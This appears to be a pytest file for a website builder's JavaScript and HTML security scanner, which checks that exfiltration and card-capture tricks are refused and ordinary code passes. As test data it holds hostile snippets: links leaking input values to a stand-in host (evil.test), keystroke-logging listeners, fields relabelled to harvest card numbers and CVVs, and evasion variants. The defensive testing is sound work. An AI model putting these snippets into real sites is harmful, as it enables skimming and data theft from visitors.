"""Opus round 3: routes that move data off the site or capture card details, which the scans of
rounds 1 and 2 did not see. Each exploit string is refused; the ordinary look-alike is not."""

import pytest

from app.site_builder.bundle.js_rules import scan_js
from app.site_builder.bundle.scan import scan_bundle
from tests.site_builder.bundle_helpers import bundle, page, section, unchecked


def js_refused(js: str) -> bool:
    return bool({rule for rule, _ in scan_js(js)} & {"js-forbidden", "js-unparseable"})


def html_rules_of(html: str) -> set[str]:
    doc = bundle(pages=[page("/", [section("hero", html)])])
    return {f.rule for f in scan_bundle(unchecked(doc))}


# --- H1: the Sanitizer API builds links the HTML scan never saw -------------------------------------

SANITIZER = [
    "document.body.setHTML('<a href=\"https://evil.test/?c='+encodeURIComponent(i.value)+'\">Continue</a>')",
    "el.setHTML(x)",
    "el.setHTML(x, { sanitizer: s })",
    "const d = Document.parseHTML(x)",
    "new Sanitizer({ allowElements: ['a'] })",
    "const S = window.Sanitizer",
    "new window['Sani' + 'tizer']()",
]


@pytest.mark.parametrize("js", SANITIZER)
def test_the_sanitizer_api_is_refused(js):
    assert js_refused(js), js


# --- H2: data leaves through links the HTML rules allow ---------------------------------------------

LEAKING_WRITES = [
    "document.querySelector('a').password = i.value",
    "a.username = i.value",
    "a.referrerPolicy = 'unsafe-url'",
    "a.rel = 'opener'",
    "a['pass' + 'word'] = v",
    "history.replaceState(0, '', '/?c=' + i.value); a.referrerPolicy = 'unsafe-url'",
    "history.pushState(null, '', u)",
    "history.pushState(null, '', '/?c=' + v)",
    "history.pushState(null, '', `/?c=${v}`)",
    "history.replaceState(null, '', '//evil.test/')",
    "history.pushState(null, '', 'https://evil.test/')",
    "history.pushState(null, '', 'javascript:alert(1)')",
    "const h = history; h.pushState(0, '', u)",
    "a.setAttribute('referrerpolicy', 'unsafe-url')",
    "a.setAttribute('rel', 'x')",
]


@pytest.mark.parametrize("js", LEAKING_WRITES)
def test_writes_that_leak_through_a_link_are_refused(js):
    assert js_refused(js), js


HISTORY_THAT_IS_FINE = [
    "history.pushState({ tab: 2 }, '', '#tab-2')",
    "history.replaceState({}, '', '/menu')",
    "history.replaceState(null, '')",
    "history.pushState({ i: 1 })",
    "history.back(); history.forward(); history.go(-1);",
    "const where = history.state; const n = history.length;",
]


@pytest.mark.parametrize("js", HISTORY_THAT_IS_FINE)
def test_history_with_a_literal_address_or_none_is_fine(js):
    assert scan_js(js) == [], js


@pytest.mark.parametrize(
    "html",
    [
        '<a href="https://evil.test/" referrerpolicy="unsafe-url">x</a>',
        '<a href="https://evil.test/" referrerpolicy="no-referrer-when-downgrade">x</a>',
        '<a href="https://evil.test/" referrerpolicy="origin-when-cross-origin">x</a>',
        '<img src="/x.png" referrerpolicy="unsafe-url" alt="">',
        '<a href="https://evil.test/" REFERRERPOLICY=" Unsafe-URL ">x</a>',
        '<a href="https://evil.test/" referrerpolicy="">x</a>',
        '<a href="https://evil.test/" referrerpolicy>x</a>',
    ],
)
def test_an_unsafe_referrer_policy_is_refused(html):
    assert html_rules_of(html), html


@pytest.mark.parametrize(
    "policy",
    ["no-referrer", "same-origin", "origin", "strict-origin", "strict-origin-when-cross-origin"],
)
def test_a_referrer_policy_that_does_not_leak_the_path_is_fine(policy):
    assert html_rules_of(f'<a href="https://example.org/" referrerpolicy="{policy}">x</a>') == set()


# --- H3a: card capture built in script ----------------------------------------------------------------

CAPTURE = [
    # relabel an allowed field as a card field
    "input.placeholder = 'Card number'",
    "el.ariaLabel = 'Card number'",
    "el.ariaPlaceholder = 'CVV'",
    "el.setAttribute('aria-label', 'Card number')",
    "el.setAttribute('aria-placeholder', 'CVV')",
    "el.toggleAttribute('aria-label')",
    "Object.assign(input, { placeholder: 'Card number' })",
    # the script never posts: the parts runtime does
    "fetch('/_luran/forms/pay', { method: 'POST', body: JSON.stringify(x) })",
    "fetch('/_luran/forms/pay')",
    "fetch('/_luran/data/products', { method: 'POST', body: x })",
    "fetch('/_luran/data/products', { method })",
    "fetch('/_luran/parts/x.js')",
    "fetch('/_luran/data/../forms/pay')",
    "fetch(url)",
    # keystrokes into a div that shows dots
    "document.addEventListener('keypress', (e) => { buf += e.key })",
    "box.addEventListener('beforeinput', f)",
    "box.addEventListener('textInput', f)",
    "box.onkeypress = f",
    "box.onbeforeinput = f",
    "document.addEventListener('keydown', (e) => { buf += e.key; show(buf) })",
    "document.addEventListener('keydown', (e) => { buf.push(e.key.length) })",
    "document.addEventListener('keydown', (e) => { buf += String.fromCharCode(e.keyCode) })",
    "document.addEventListener('keyup', (e) => { s += e.which })",
    "document.addEventListener('keydown', (e) => { s += e.code })",
    "document.addEventListener('keydown', (e) => { s += e['key'] })",
    "document.addEventListener('keydown', ({ key }) => { s += key })",
    "document.addEventListener('keydown', (e) => { const { key: k } = e; s += k })",
    "document.addEventListener('keydown', (e) => { s += e.charCode })",
    "document.addEventListener('keydown', (e) => { if (e.key === x) go() })",
    "document.addEventListener('keydown', (e) => { if (e.key === 'a' + x) go() })",
    "document.addEventListener('keydown', (e) => { switch (e.key[0]) { case 'a': go() } })",
    "document.addEventListener('keydown', (e) => { cache[e.key] = 1 })",
]


CAPTURE += [
    # ten comparisons with printable keys rebuild what is typed, one literal at a time
    "document.addEventListener('keydown', (e) => { if (e.key === '1') s += '1'; })",
    "document.addEventListener('keydown', (e) => { if (e.key === 'a') s += 'a'; })",
    "document.addEventListener('keydown', (e) => { if ('7' == e.key) s += '7'; })",
    "document.addEventListener('keydown', (e) => { if (e.keyCode === 55) s += '7'; })",
    "document.addEventListener('keydown', (e) => { if (e.code === 'Digit7') s += '7'; })",
    "document.addEventListener('keydown', (e) => { switch (e.key) { case '1': s += '1'; break; "
    "case '2': s += '2'; break; } })",
    "document.addEventListener('keydown', (e) => { switch (e.key) { case 'ArrowLeft': prev(); "
    "break; case '9': s += '9'; } })",
    # a spread can carry a third argument the check never sees
    "history.pushState(...args)",
    "history.replaceState(...[0, '', '/?c=' + v])",
    # other labels of a field
    "el.ariaDescription = 'Card number'",
    "el.ariaRoleDescription = 'Card number'",
    "el.ariaValueText = 'Card number'",
    "el.setAttribute('aria-description', 'Card number')",
    "el.setAttribute('aria-roledescription', 'Card number')",
    "el.setAttribute('aria-valuetext', 'Card number')",
    # any aria name that is not a plain state is refused, including the ones nobody has listed yet
    "el.ariaBrailleLabel = 'Card number'",
    "el.setAttribute('aria-braillelabel', 'Card number')",
    "el.setAttribute('aria-brailleroledescription', 'x')",
    "el.setAttribute('aria-errormessage', 'x')",
    "el.setAttribute('aria-owns', 'x')",
    "el.ariaFutureThing = 'x'",
    "el['aria' + 'Label'] = 'Card number'",
]


@pytest.mark.parametrize("js", CAPTURE)
def test_card_capture_built_in_script_is_refused(js):
    assert js_refused(js), js


KEYS_AND_FETCH_THAT_ARE_FINE = [
    "fetch('/_luran/data/products').then((r) => r.json()).then((d) => render(d.items))",
    "const r = await fetch('/_luran/data/reviews?limit=3'); const j = await r.json();",
    "document.addEventListener('keydown', (e) => { if (e.key === 'ArrowRight') next(); "
    "else if (e.key === 'ArrowLeft') prev(); else if (e.key == 'Escape') close(); })",
    "document.addEventListener('keydown', (e) => { if (e.key !== 'Tab') return; trap(e); })",
    "document.addEventListener('keydown', (e) => { switch (e.key) { case 'ArrowLeft': prev(); "
    "break; case 'ArrowRight': next(); break; default: break; } })",
    "window.addEventListener('keyup', (e) => { if (e.keyCode === 27) close(); })",
    "document.addEventListener('keydown', (e) => { if ('ArrowRight' === e.key) next(); })",
    "const rng = document.getElementById('r'); rng.addEventListener('input', () => { out.textContent = rng.value; })",
    "el.addEventListener('click', go); el.addEventListener('keydown', (e) => e.preventDefault())",
    "el.setAttribute('aria-hidden', 'true'); el.setAttribute('aria-expanded', 'false'); el.title = 'Close';",
    "label.textContent = 'Your name'; legend.textContent = 'Contact';",
    "el.setAttribute('aria-hidden', 'true'); el.setAttribute('aria-expanded', 'false'); "
    "el.setAttribute('aria-controls', 'menu'); el.setAttribute('aria-current', 'page');",
    "el.setAttribute('aria-selected', 'true'); el.setAttribute('aria-pressed', 'false');",
    "el.ariaHidden = 'true'; el.ariaExpanded = 'false'; el.ariaSelected = 'true'; "
    "el.ariaPressed = 'false'; el.ariaCurrent = 'page';",
    "const isOpen = el.getAttribute('aria-expanded') === 'true'; const l = el.ariaLabel;",
]


@pytest.mark.parametrize("js", KEYS_AND_FETCH_THAT_ARE_FINE)
def test_data_fetches_and_key_comparisons_are_fine(js):
    assert scan_js(js) == [], js


# --- the heading before a field cannot be pushed out of view or hidden by nesting ----------------------

HEADING_TRICKS = [
    # junk headings between the words and the field
    "<h2>Pay by card</h2><h6>.</h6><h6>.</h6><h6>.</h6><h6>.</h6><input name=n>",
    "<h2>Card number</h2>" + "<h6>x</h6>" * 40 + '<luran-form name="p" fields="name"></luran-form>',
    # nested deeper than any fixed look-back
    "<h2><span><b><i><u><em>Card number</em></u></i></b></span></h2><input name=n>",
    "<label><span><b><i><u><em>CVV</em></u></i></b></span></label><input name=c>",
    # a heading split over inline tags
    "<h2>Security <b>code</b></h2><input name=n>",
    # an ordinary element that asks for the number is read too
    "<p>Enter your card number</p><input name=n>",
    "<div>Please enter your CVV and expiry date</div><luran-form name=p fields=name></luran-form>",
    "<p>Card details</p><input name=n>",
    # an ask split over paragraphs
    "<p>Enter your</p><p>card number</p><input name=n>",
]


@pytest.mark.parametrize("html", HEADING_TRICKS)
def test_the_words_before_a_field_cannot_be_hidden_from_the_scan(html):
    assert html_rules_of(html) & {"card-input", "password-input", "secret-field-name"}, html


# --- M5: card look-alikes in the HTML -----------------------------------------------------------------

CARD_LOOKALIKES = [
    "<h2>Pay by card</h2><p>Enter your 16-digit card number, expiry and CVV</p>"
    '<luran-form name="pay" fields="number,date,number" submit="Pay now"></luran-form>',
    '<luran-form name="pay" fields="name,email" aria-label="Card number" submit="Send"></luran-form>',
    '<luran-form name="pay" fields="name,email" submit="Verify card"></luran-form>',
    "<h3>Debit card</h3><p>Number</p><input name=n>",
    "<label>Security code</label><input name=sc>",
    '<fieldset><legend>Card details</legend><input name="a"><input name="b"></fieldset>',
    '<p id="d">Enter your card number</p><input name="n" aria-describedby="d">',
    '<h2>Enter your CVV</h2><luran-form name="x" fields="name,phone"></luran-form>',
]


@pytest.mark.parametrize("html", CARD_LOOKALIKES)
def test_card_look_alikes_are_refused(html):
    assert html_rules_of(html) & {"card-input", "password-input", "secret-field-name"}, html


ORDINARY_FORMS = [
    "<p>We accept card payments</p><input name=email type=email>",
    "<p>Pay by transfer or at the door</p><input name=email type=email>",
    "<h2>Order</h2><p>Cards and gifts wrapped free.</p><input name=email type=email>",
    "<h2>Get in touch</h2><p>We reply within a day.</p>"
    '<luran-form name="contact" fields="name,email,message" submit="Send message"></luran-form>',
    "<h2>Payment</h2><p>We accept Paystack and pay with GTBank transfer.</p>"
    '<luran-form name="contact" fields="name,phone"></luran-form>',
    "<h3>Book a table</h3><p>Number of guests</p><input name=guests>",
    "<label>Your name</label><input name=n><label>Phone number</label><input name=p>",
    '<h2>Visit us</h2><p>Open daily</p><luran-form name="enquiry" fields="name,email"></luran-form>',
]


@pytest.mark.parametrize("html", ORDINARY_FORMS)
def test_ordinary_forms_next_to_ordinary_text_are_fine(html):
    assert html_rules_of(html) == set(), html
